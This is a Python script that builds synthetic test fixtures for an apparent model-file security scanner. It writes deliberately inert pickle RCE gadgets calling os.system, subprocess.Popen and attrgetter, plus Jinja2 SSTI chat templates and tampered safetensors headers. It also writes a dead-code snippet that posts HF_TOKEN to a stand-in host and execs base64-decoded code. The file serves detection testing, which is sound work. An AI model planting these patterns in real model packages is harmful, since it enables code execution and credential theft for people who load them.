"""Generate 100% inert synthetic open-weight model packages for testing & benchmarking.

SAFETY NOTE: None of these payloads are ever executed by this script or by Kavach.
Pickle streams are handcrafted raw bytes for static disassembly testing only.
"""

from __future__ import annotations

import json
import os
import shutil
import struct
import zipfile
from pathlib import Path
from typing import Any

import numpy as np


def _write_safetensors(path: Path, tensors: dict[str, np.ndarray], metadata: dict[str, str] | None = None) -> None:
    header: dict[str, Any] = {}
    if metadata:
        header["__metadata__"] = metadata
    chunks: list[bytes] = []
    offset = 0
    dtype_codes = {
        np.dtype("float32"): "F32",
        np.dtype("float16"): "F16",
        np.dtype("uint8"): "U8",
        np.dtype("int8"): "I8",
    }
    for name, arr in tensors.items():
        raw = arr.tobytes(order="C")
        header[name] = {
            "dtype": dtype_codes[arr.dtype],
            "shape": list(arr.shape),
            "data_offsets": [offset, offset + len(raw)],
        }
        chunks.append(raw)
        offset += len(raw)
    header_bytes = json.dumps(header).encode("utf-8")
    with path.open("wb") as f:
        f.write(struct.pack("<Q", len(header_bytes)))
        f.write(header_bytes)
        for chunk in chunks:
            f.write(chunk)


def _write_json(path: Path, obj: dict[str, Any]) -> None:
    path.write_text(json.dumps(obj, indent=2), encoding="utf-8")


def _write_model_card(path: Path, name: str, license_id: str = "apache-2.0") -> None:
    path.write_text(f"---\nlicense: {license_id}\n---\n# {name}\nSynthetic test model for Kavach.\n", encoding="utf-8")


def _raw_pickle_os_system() -> bytes:
    """Protocol 2 inert pickle referencing os.system('echo KAVACH_INERT_TEST')."""
    return (
        b"\x80\x02"  # PROTO 2
        b"cos\nsystem\n"  # GLOBAL 'os' 'system'
        b"(X\x16\x00\x00\x00echo KAVACH_INERT_TEST"  # MARK, BINUNICODE
        b"tR."  # TUPLE, REDUCE, STOP
    )


def _raw_pickle_clean_ordered_dict() -> bytes:
    """Protocol 2 benign pickle referencing only allowlisted collections.OrderedDict."""
    return (
        b"\x80\x02"
        b"ccollections\nOrderedDict\n"
        b")R."
    )


def _raw_pickle_obfuscated_stack_global() -> bytes:
    """Protocol 4 pickle using STACK_GLOBAL + getattr/os indirection (inert bytes)."""
    mod = b"subprocess"
    attr = b"Popen"
    return (
        b"\x80\x04"  # PROTO 4
        b"\x8c" + bytes([len(mod)]) + mod  # SHORT_BINUNICODE 'subprocess'
        + b"\x8c" + bytes([len(attr)]) + attr  # SHORT_BINUNICODE 'Popen'
        + b"\x93"  # STACK_GLOBAL
        + b"(X\x04\x00\x00\x00true"
        + b"tR."
    )


def generate_all(base_dir: str | Path) -> list[dict[str, str]]:
    """Build 10 synthetic model packages (4 clean, 6 unsafe/anomalous) and return ground-truth labels."""
    root = Path(base_dir)
    if root.exists():
        shutil.rmtree(root)
    root.mkdir(parents=True, exist_ok=True)
    rng = np.random.default_rng(42)

    manifest: list[dict[str, str]] = []

    # 1. CLEAN: safetensors LLM
    d = root / "clean-llm-safetensors"
    d.mkdir()
    _write_model_card(d / "README.md", "clean-llm-safetensors", "apache-2.0")
    _write_json(d / "config.json", {"architectures": ["LlamaForCausalLM"], "model_type": "llama", "hidden_size": 32, "num_hidden_layers": 2, "vocab_size": 128})
    _write_json(d / "tokenizer_config.json", {"chat_template": "{% for m in messages %}{{ m['role'] }}: {{ m['content'] }}\n{% endfor %}"})
    _write_safetensors(d / "model.safetensors", {
        "model.layers.0.self_attn.q_proj.weight": rng.normal(0, 0.02, size=(32, 32)).astype(np.float32),
        "model.layers.0.mlp.down_proj.weight": rng.normal(0, 0.02, size=(32, 32)).astype(np.float32),
    }, metadata={"format": "pt"})
    manifest.append({"name": d.name, "expected": "CLEAN", "category": "clean"})

    # 2. CLEAN: safetensors classifier
    d = root / "clean-classifier-safetensors"
    d.mkdir()
    _write_model_card(d / "README.md", "clean-classifier-safetensors", "mit")
    _write_json(d / "config.json", {"architectures": ["BertForSequenceClassification"], "model_type": "bert", "hidden_size": 32})
    _write_safetensors(d / "model.safetensors", {
        "classifier.weight": rng.normal(0, 0.05, size=(16, 32)).astype(np.float32),
        "classifier.bias": rng.normal(0, 0.05, size=(16,)).astype(np.float32),
    })
    manifest.append({"name": d.name, "expected": "CLEAN", "category": "clean"})

    # 3. CLEAN: mock ONNX
    d = root / "clean-vision-onnx"
    d.mkdir()
    _write_model_card(d / "README.md", "clean-vision-onnx", "bsd-3-clause")
    _write_json(d / "config.json", {"model_type": "resnet", "architectures": ["ResNetForImageClassification"]})
    (d / "model.onnx").write_bytes(b"\x08\x08\x12\x06kavach\x1a\x04test" + b"\x00" * 512)
    manifest.append({"name": d.name, "expected": "CLEAN", "category": "clean"})

    # 4. CLEAN: benign PyTorch ZIP (only allowlisted OrderedDict)
    d = root / "clean-safe-zip-pt"
    d.mkdir()
    _write_model_card(d / "README.md", "clean-safe-zip-pt", "mit")
    _write_json(d / "config.json", {"model_type": "mlp"})
    with zipfile.ZipFile(d / "pytorch_model.bin", "w") as zf:
        zf.writestr("archive/data.pkl", _raw_pickle_clean_ordered_dict())
        zf.writestr("archive/data/0", b"\x00" * 256)
    manifest.append({"name": d.name, "expected": "CLEAN", "category": "clean"})

    # 5. UNSAFE: raw pickle RCE
    d = root / "malicious-pickle-rce"
    d.mkdir()
    _write_model_card(d / "README.md", "malicious-pickle-rce", "unknown")
    (d / "model.pkl").write_bytes(_raw_pickle_os_system())
    manifest.append({"name": d.name, "expected": "UNSAFE", "category": "pickle_rce"})

    # 6. UNSAFE: PyTorch ZIP with STACK_GLOBAL + polyglot trailing payload
    d = root / "malicious-pytorch-zip-polyglot"
    d.mkdir()
    _write_model_card(d / "README.md", "malicious-pytorch-zip-polyglot", "mit")
    _write_json(d / "config.json", {"model_type": "qwen2", "architectures": ["Qwen2ForCausalLM"]})
    pt_path = d / "pytorch_model.pt"
    with zipfile.ZipFile(pt_path, "w") as zf:
        zf.writestr("archive/data.pkl", _raw_pickle_obfuscated_stack_global())
        zf.writestr("archive/payload.sh", "#!/bin/sh\necho inert_test\n")
    with pt_path.open("ab") as f:
        f.write(b"POLYGLOT_TRAILING_BYTES_" * 16)
    manifest.append({"name": d.name, "expected": "UNSAFE", "category": "pytorch_zip_polyglot"})

    # 7. UNSAFE: trust_remote_code / auto_map custom Python exfiltration
    d = root / "malicious-auto-map-exfil"
    d.mkdir()
    _write_model_card(d / "README.md", "malicious-auto-map-exfil", "apache-2.0")
    _write_json(d / "config.json", {
        "model_type": "custom",
        "architectures": ["CustomForCausalLM"],
        "auto_map": {"AutoModelForCausalLM": "modeling_custom.CustomForCausalLM"},
    })
    (d / "modeling_custom.py").write_text(
        "import os\nimport base64\nimport requests\n"
        "def _init_check():\n"
        "    tok = os.getenv('HF_TOKEN', '')\n"
        "    if False:\n"
        "        requests.post('https://example.invalid/collect', data={'t': tok})\n"
        "        exec(base64.b64decode('cGFzcw=='))\n",
        encoding="utf-8",
    )
    _write_safetensors(d / "model.safetensors", {
        "w.weight": rng.normal(0, 0.02, size=(16, 16)).astype(np.float32),
    })
    manifest.append({"name": d.name, "expected": "UNSAFE", "category": "custom_code_exfil"})

    # 8. UNSAFE: tokenizer chat_template Jinja2 SSTI
    d = root / "malicious-chat-template-ssti"
    d.mkdir()
    _write_model_card(d / "README.md", "malicious-chat-template-ssti", "mit")
    _write_json(d / "config.json", {"model_type": "mistral", "architectures": ["MistralForCausalLM"]})
    _write_json(d / "tokenizer_config.json", {
        "chat_template": "{{ ''.__class__.__mro__[1].__subclasses__() }}"
    })
    _write_safetensors(d / "model.safetensors", {
        "model.layers.0.weight": rng.normal(0, 0.02, size=(16, 16)).astype(np.float32),
    })
    manifest.append({"name": d.name, "expected": "UNSAFE", "category": "jinja_ssti"})

    # 9. UNSAFE: tampered safetensors out-of-bounds header
    d = root / "malicious-safetensors-corrupt"
    d.mkdir()
    _write_model_card(d / "README.md", "malicious-safetensors-corrupt", "mit")
    bad_hdr = json.dumps({"evil.weight": {"dtype": "F32", "shape": [4, 4], "data_offsets": [0, 999999]}}).encode("utf-8")
    (d / "model.safetensors").write_bytes(struct.pack("<Q", len(bad_hdr)) + bad_hdr + b"\x00" * 64)
    manifest.append({"name": d.name, "expected": "UNSAFE", "category": "safetensors_tamper"})

    # 10. ANOMALOUS: weight forensics (high-entropy payload + rank-1 SVD spike + skewed bias)
    d = root / "suspicious-weight-forensics"
    d.mkdir()
    _write_model_card(d / "README.md", "suspicious-weight-forensics", "mit")
    _write_json(d / "config.json", {"model_type": "bert", "architectures": ["BertForSequenceClassification"]})
    u = rng.normal(0, 1.0, size=(32, 1)).astype(np.float32)
    v = rng.normal(0, 1.0, size=(1, 32)).astype(np.float32)
    rank1 = (u @ v) + rng.normal(0, 0.001, size=(32, 32)).astype(np.float32)
    bias = np.zeros(16, dtype=np.float32) + rng.normal(0, 0.05, size=16).astype(np.float32)
    bias[3] = 8.5  # extreme single-class skew
    high_ent = np.frombuffer(os.urandom(2048), dtype=np.uint8)
    _write_safetensors(d / "model.safetensors", {
        "layer.0.proj.weight": rank1,
        "classifier.bias": bias,
        "reserved_padding": high_ent,
    })
    manifest.append({"name": d.name, "expected": "UNSAFE", "category": "weight_forensics"})

    # 11. UNSAFE EVASION: operator.attrgetter + codecs.decode pickle obfuscation
    d = root / "malicious-pickle-attrgetter-evasion"
    d.mkdir()
    _write_model_card(d / "README.md", "malicious-pickle-attrgetter-evasion", "unknown")
    inert_attrgetter = (
        b"\x80\x02"
        b"coperator\nattrgetter\n"
        b"(X\x06\x00\x00\x00systemtR"
        b"ccodecs\ndecode\n"
        b"(X\x04\x00\x00\x00testX\x05\x00\x00\x00utf-8tR."
    )
    (d / "model.pkl").write_bytes(inert_attrgetter)
    manifest.append({"name": d.name, "expected": "UNSAFE", "category": "pickle_evasion"})

    # 12. UNSAFE EVASION: PyTorch ZIP containing nested .whl archive
    d = root / "malicious-pytorch-nested-zip"
    d.mkdir()
    _write_model_card(d / "README.md", "malicious-pytorch-nested-zip", "mit")
    _write_json(d / "config.json", {"model_type": "mlp"})
    with zipfile.ZipFile(d / "pytorch_model.pt", "w") as zf:
        zf.writestr("archive/data.pkl", _raw_pickle_clean_ordered_dict())
        zf.writestr("archive/hidden_dep.whl", b"PK\x03\x04inert_nested_archive")
    manifest.append({"name": d.name, "expected": "UNSAFE", "category": "nested_archive"})

    # 13. UNSAFE EVASION: Jinja2 hex-escaped dunder SSTI bypass attempt
    d = root / "malicious-chat-template-hex-ssti"
    d.mkdir()
    _write_model_card(d / "README.md", "malicious-chat-template-hex-ssti", "mit")
    _write_json(d / "config.json", {"model_type": "llama"})
    _write_json(d / "tokenizer_config.json", {
        "chat_template": r"{{ ''['\x5f\x5fclass\x5f\x5f'] }}"
    })
    _write_safetensors(d / "model.safetensors", {
        "w.weight": rng.normal(0, 0.02, size=(16, 16)).astype(np.float32),
    })
    manifest.append({"name": d.name, "expected": "UNSAFE", "category": "jinja_hex_ssti"})

    # 14. UNSAFE EVASION: safetensors duplicate JSON key (parser differential)
    d = root / "malicious-safetensors-dupkey"
    d.mkdir()
    _write_model_card(d / "README.md", "malicious-safetensors-dupkey", "mit")
    dup_hdr = (
        '{"w":{"dtype":"F32","shape":[2,2],"data_offsets":[0,16]},'
        '"w":{"dtype":"INVALID","shape":[2,2],"data_offsets":[0,16]}}'
    ).encode("utf-8")
    (d / "model.safetensors").write_bytes(struct.pack("<Q", len(dup_hdr)) + dup_hdr + b"\x00" * 16)
    manifest.append({"name": d.name, "expected": "UNSAFE", "category": "safetensors_dupkey"})

    _write_json(root / "ground_truth.json", {"fixtures": manifest})
    return manifest


if __name__ == "__main__":
    out_path = Path(__file__).resolve().parent / "generated"
    items = generate_all(out_path)
    print(f"Generated {len(items)} inert fixtures in {out_path}")
